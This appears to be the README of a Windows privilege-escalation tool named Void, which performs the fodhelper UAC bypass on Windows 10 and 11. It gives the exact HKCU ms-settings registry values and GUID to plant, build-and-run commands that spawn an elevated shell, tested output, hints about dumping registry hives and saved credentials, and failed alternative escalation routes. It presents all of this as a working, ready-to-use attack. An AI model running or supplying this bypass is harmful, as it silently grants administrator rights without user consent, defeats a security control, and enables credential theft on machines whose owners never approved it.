# Void — Windows 10/11 fodhelper UAC bypass

Medium → High (admin) auto-elevation on Windows 10/11. No prompt, no
corruption, no reboot. **Tested working on Windows 10 and 11**

## How it works

`fodhelper.exe` is a Microsoft-signed, UAC **auto-elevating** binary. It is
shipped to resolve the `ms-settings` protocol. In HKLM that protocol has a
`DelegateExecute` GUID and **no command**, so the lookup falls through to the
signed COM delegate. Windows checks `HKCU\Software\Classes` **before** HKLM.

Void plants:

```
HKCU\Software\Classes\ms-settings\Shell\Open\command
  (Default)        = <payload.exe>
  DelegateExecute  = 4ed3a719-cea8-4bd9-910d-e252f997afc2
```

then launches `fodhelper.exe`. Windows resolves `ms-settings` from HKCU, sees
`DelegateExecute`, and spawns the payload with the auto-elevated (High) token.

- Payload inherits **High integrity** (`S-1-16-12288`) with
  `BUILTIN\Administrators` **enabled** (not deny-only).
- The GUID **must be unbraced** (`4ed3a719-...`), not `{4ed3a719-...}`. That
  one detail is why naive fodhelper recipes silently do nothing.

## Build & run

```bat
build.bat
Void.exe          :: bypass + print elevated token
Void.exe -shell   :: bypass + spawn elevated cmd
```

Requirements: Windows 10/11 with default UAC, account in Administrators
(filtered token), .NET Framework 4 (in-box `csc.exe`). No admin, no tools.

## What "High" means here

High integrity = full admin capability for this session: read/write admin-only
paths, load drivers, create services, `reg save` hive and `runas /savecred`
hashes, etc. It is not the SYSTEM desktop (`WinSta0\Default`) — to reach
*system* on the secure desktop from here you'd chain a token-steal
(`Get-System` style) once elevated.

## Why not the other primitives

Tried on this exact box, all dead ends (documented, not guesses):

- **Search\Data / CryptnetUrlCache / WSL / GameInput DLL dice** — their
  imports resolve entirely from `System32`; a file under the user dir is never
  loaded. `Search\Data` is not on any load path.
- **WER host plant** (`ProgramData\...\WER\ReportQueue`) — the handled
  `-upload` path runs the staged host as the *calling user*, not SYSTEM, and
  CLR crashes don't populate a per-user ReportQueue on 19045.
- **`schtasks /RU SYSTEM`** — Access denied from a Medium token.
- **Unquoted service dirs / writable Program Files trees** — none writable here.

fodhelper is the one that actually fires without a prompt.

## Cleanup

```bat
reg delete "HKCU\Software\Classes\ms-settings" /f
```

## Tested output

```
token    standard user
[*] HKCU ms-settings hijacked -> ...\voidhost.exe
[*] launching signed auto-elevator: fodhelper.exe
[+] ELEVATED CONTEXT REACHED.
... BUILTIN\Administrators ... Enabled group
    Mandatory Label\High Mandatory Level   S-1-16-12288
```

Authorized testing only.
